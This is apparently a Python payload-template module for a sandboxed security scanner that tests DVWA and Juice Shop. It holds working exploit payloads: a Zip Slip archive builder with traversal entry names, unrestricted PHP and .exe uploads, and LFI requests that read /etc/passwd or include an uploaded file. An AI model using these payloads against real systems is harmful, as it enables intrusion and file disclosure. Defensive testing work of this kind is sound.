"""Unrestricted file-upload and path-traversal payload templates.

Covers both apps' documented upload paths and DVWA's separate, dedicated
path-traversal/LFI module -- these are genuinely two different modules in
DVWA, not one, which this file's template set reflects deliberately rather
than conflating them:

- DVWA's upload module (``vulnerabilities/upload/``) saves under
  ``basename($_FILES['uploaded']['name'])`` -- confirmed directly from
  digininja/DVWA's own source in sandbox/dvwa/docker-compose.fragment.yml's
  comments. ``basename()`` strips any directory component, INCLUDING a
  `../` traversal sequence -- so this endpoint is vulnerable to
  unrestricted file *type* (no extension/content check at low security)
  but is NOT itself vulnerable to filename-based path traversal. No
  template below claims otherwise.
- DVWA's actual path-traversal/LFI surface is the separate File Inclusion
  module (``vulnerabilities/fi/?page=``), which passes its ``page``
  parameter straight into ``include()`` with no validation at low
  security -- both a relative traversal sequence and a bare absolute path
  work, since PHP's ``include()`` does not care which form it's given.

Both DVWA templates below are designed to work together as a two-step
combo: ``dvwa_upload_unrestricted_type`` plants a canary-bearing PHP file
at a known, predictable name inside the dvwa-uploads volume; the LFI
template includes that exact file back by absolute path, proving the LFI
module can read (and, since it's PHP, execute) an arbitrary file on the
filesystem -- using a canary we planted ourselves rather than depending on
guessing the exact format of a fixed system file like /etc/passwd. A
separate, no-canary /etc/passwd template is also included, since that is
the classic, standalone confirmation technique that needs no companion
step.

Juice Shop's own upload/traversal surface:
- ``POST /file-upload`` (the complaint-attachment upload) is documented to
  restrict uploads to .pdf/.zip via its "Upload Type" challenge -- the
  restriction is incompletely enforced server-side, which is exactly what
  that challenge exploits.
- The "Zip Slip" challenge (a real, famous vulnerability class, named by
  Snyk in 2018, that Juice Shop deliberately includes) is triggered by
  uploading a ZIP whose internal entry names contain path-traversal
  sequences, which Juice Shop's server-side extraction logic is documented
  to write out unsanitized.

ASSUMPTIONS FLAGGED FOR LIVE VERIFICATION (neither re-confirmed against a
live v20.3.0 container in this session):
- The complaint-upload multipart field name is assumed to be ``file``.
- The Zip Slip trigger's exact extraction-base-directory and entry-naming
  requirement is assumed well-documented in public write-ups but not
  re-derived from this exact pinned tag's source. The success criteria
  below only claims filesystem_write evidence IF the planted file is found
  under the already-externally-readable ``/juice-shop/data`` volume --
  if the live extraction logic uses a different base directory, this
  specific template needs its target path updated at Phase 1 bring-up.
"""

import io
import zipfile

from ._shared import (
    CANARY_PLACEHOLDER,
    PayloadTemplate,
    canary_in_http_response,
    filesystem_write_contains_canary,
    http_response_pattern,
)

_C = CANARY_PLACEHOLDER
_DVWA_UPLOADS_PATH = "/var/www/html/hackable/uploads"
_JUICESHOP_DATA_PATH = "/juice-shop/data"


def build_zip_slip_payload(canary: str) -> bytes:
    """Build a real, minimal ZIP archive carrying path-traversal entry names.

    Two entries are included to maximize the chance one lands somewhere
    externally verifiable, regardless of exactly how the vulnerable
    extractor resolves relative paths: a long relative-traversal entry name
    aimed at the already-mounted juice-shop-data volume, and a bare
    absolute-path entry name at the same target, since some vulnerable
    extractors honor an absolute entry name directly, ignoring the
    extraction base directory entirely.

    Takes the already-resolved canary directly (not the generic
    ``{{SG_CANARY}}`` placeholder) because a ZIP's local-file-header
    records each entry's exact byte length -- a naive placeholder-for-
    canary byte substitution on pre-built archive bytes would desync those
    length fields whenever the two strings differ in length, corrupting
    the archive. Building the archive fresh, with the real canary already
    baked in, avoids that failure mode entirely. See
    ``PayloadTemplate.file_content_builder`` in ``_shared.py``.

    Uses Python's ``zipfile`` module exactly as documented: it does not
    sanitize or normalize entry names on write, which is precisely the
    behavior real vulnerable extractors share and the reason Zip Slip is
    exploitable at all -- this is standard library usage, not a workaround.
    """
    content = f"sentinelgate-zip-slip-canary:{canary}".encode("utf-8")
    relative_name = "../" * 8 + f"juice-shop/data/sg_{canary}.txt"
    absolute_name = f"/juice-shop/data/sg_{canary}.txt"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, mode="w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr(relative_name, content)
        zf.writestr(absolute_name, content)
    return buf.getvalue()


PAYLOADS: list[PayloadTemplate] = [
    # ------------------------------------------------------------------
    # Juice Shop
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="juiceshop_upload_type_bypass",
        vuln_class="upload_traversal",
        technique="unrestricted_file_type",
        http_method="POST",
        path_pattern="/file-upload",
        applicable_targets=["juice-shop"],
        file_field_name="file",
        file_name_template="sg_" + _C + ".exe",
        file_content_template="sentinelgate-upload-canary:" + _C,
        file_content_type="application/octet-stream",
        success_criteria=http_response_pattern(
            "Juice Shop's 'Upload Type' challenge: a file with neither a "
            ".pdf nor .zip extension is nonetheless ACCEPTED (2xx), "
            "proving the extension restriction is enforced incompletely "
            "(e.g. client-side only, or an incomplete server-side check). "
            "204 is included because Juice Shop's real upload-acceptance "
            "endpoint returns 204 No Content on success (confirmed live "
            "against v20.3.0 via the mitmproxy flow log) -- omitting it "
            "scored a genuinely successful upload, independently confirmed "
            "by Juice Shop's own challenge tracker, as not_exploitable "
            "(ARCHITECTURE_REVIEW.md Sec5.1).",
            status_codes=(200, 201, 204),
        ),
        cwe="CWE-434",
        description="Unrestricted file upload via the complaint-attachment endpoint.",
        notes=(
            "Evidence limited to http_response (acceptance status code): "
            "the on-disk storage path for this upload feature is not "
            "confirmed to be externally readable via any volume currently "
            "defined in sandbox/juice-shop/docker-compose.fragment.yml "
            "(only /juice-shop/data, the SQLite DB path, is mounted). If "
            "a future phase confirms/mounts the real storage directory, "
            "filesystem_write evidence could be added then. Multipart "
            "field name 'file' is an assumption -- see module docstring."
        ),
    ),
    PayloadTemplate(
        name="juiceshop_zip_slip_traversal",
        vuln_class="upload_traversal",
        technique="path_traversal_via_archive",
        http_method="POST",
        path_pattern="/file-upload",
        applicable_targets=["juice-shop"],
        file_field_name="file",
        file_name_template="sg_" + _C + ".zip",
        file_content_builder=build_zip_slip_payload,
        file_content_type="application/zip",
        success_criteria=filesystem_write_contains_canary(
            "Juice Shop's documented 'Zip Slip' challenge (CWE-22 via "
            "malicious ZIP entry names during server-side extraction): "
            "if the server extracts this archive's entries without "
            "sanitizing their names, the canary-bearing file lands "
            "outside the intended extraction directory -- here, inside "
            "the already-externally-readable juice-shop-data volume.",
            also=("canary_exfiltrated",),
        ),
        cwe="CWE-22",
        description="Path traversal via malicious ZIP entry names (Zip Slip), delivered through the upload endpoint.",
        notes=(
            "Exact extraction trigger/base-directory NOT re-verified "
            "against the live v20.3.0 image in this session -- see "
            "module docstring's flagged assumptions."
        ),
    ),
    # ------------------------------------------------------------------
    # DVWA
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="dvwa_upload_unrestricted_type",
        vuln_class="upload_traversal",
        technique="unrestricted_file_type",
        http_method="POST",
        path_pattern="/vulnerabilities/upload/",
        applicable_targets=["dvwa"],
        file_field_name="uploaded",
        file_name_template="sg_" + _C + ".php",
        file_content_template='<?php echo "' + _C + '"; ?>',
        file_content_type="application/x-php",
        form_fields_template={"Upload": "Upload"},
        success_criteria=filesystem_write_contains_canary(
            "DVWA's upload module applies no extension/content-type "
            "check at low security: a PHP file is accepted and saved "
            "verbatim under hackable/uploads/ (the already-mounted "
            "dvwa-uploads volume). A follow-up HTTP GET of the uploaded "
            "path returning the canary in its body additionally proves "
            "Apache both stored AND executed it, not merely stored it.",
            also=("http_response", "canary_exfiltrated"),
        ),
        cwe="CWE-434",
        description="Unrestricted file upload (PHP web-shell content accepted) via DVWA's upload module.",
        notes=(
            "Low security only -- no CSRF token required at that level. "
            "Also serves as step 1 of a combo with "
            "dvwa_lfi_traversal_read_planted_canary below: both must use "
            "the SAME canary value for the combo to work, since the "
            "LFI template's target path is derived from this one's "
            "filename."
        ),
    ),
    PayloadTemplate(
        name="dvwa_lfi_passwd_classic",
        vuln_class="upload_traversal",
        technique="path_traversal_lfi",
        http_method="GET",
        path_pattern="/vulnerabilities/fi/",
        applicable_targets=["dvwa"],
        query_params_template={
            "page": "../../../../../../../../etc/passwd",
            "sg_canary": _C,  # inert extra param, ignored by DVWA, for request/log correlation only
        },
        success_criteria=http_response_pattern(
            "The classic, standalone DVWA LFI confirmation: /etc/passwd "
            "has a well-known, stable line structure (root account first, "
            "colon-separated fields, /bin/ shell paths) that is "
            "trivially fingerprintable without needing any planted data.",
            body_substrings_all=("root:",),
            body_substrings_any=("/bin/", "/sbin/"),
        ),
        cwe="CWE-22",
        description="Path traversal / local file inclusion via DVWA's File Inclusion module.",
        notes=(
            "No canary-based EVIDENCE is used -- reads a fixed system file, "
            "not planted data -- but the canary is still attached as an "
            "inert, ignored extra query param purely so this request is "
            "correlatable in the mitmproxy coverage log like every other "
            "template in this library."
        ),
    ),
    PayloadTemplate(
        name="dvwa_lfi_traversal_read_planted_canary",
        vuln_class="upload_traversal",
        technique="path_traversal_lfi",
        http_method="GET",
        path_pattern="/vulnerabilities/fi/",
        applicable_targets=["dvwa"],
        query_params_template={"page": _DVWA_UPLOADS_PATH + "/sg_" + _C + ".php"},
        success_criteria=canary_in_http_response(
            "PHP's include() accepts a bare absolute path with no "
            "validation at low security; including the PHP file planted "
            "by dvwa_upload_unrestricted_type back by its known absolute "
            "path both reads AND executes it, printing the canary into "
            "THIS endpoint's own response -- proving arbitrary file "
            "inclusion with a canary we planted ourselves rather than "
            "depending on a fixed system file's exact content."
        ),
        cwe="CWE-22",
        description="Path traversal / LFI, combo step 2: read back a self-planted canary file by absolute path.",
        notes=(
            "Combo step 2 of 2 -- run dvwa_upload_unrestricted_type "
            "FIRST with the SAME canary value, then this template "
            "second. This template alone, without that companion step "
            "having run first with a matching canary, will correctly "
            "render but will not find anything (expected -- there is "
            "nothing planted yet)."
        ),
    ),
]
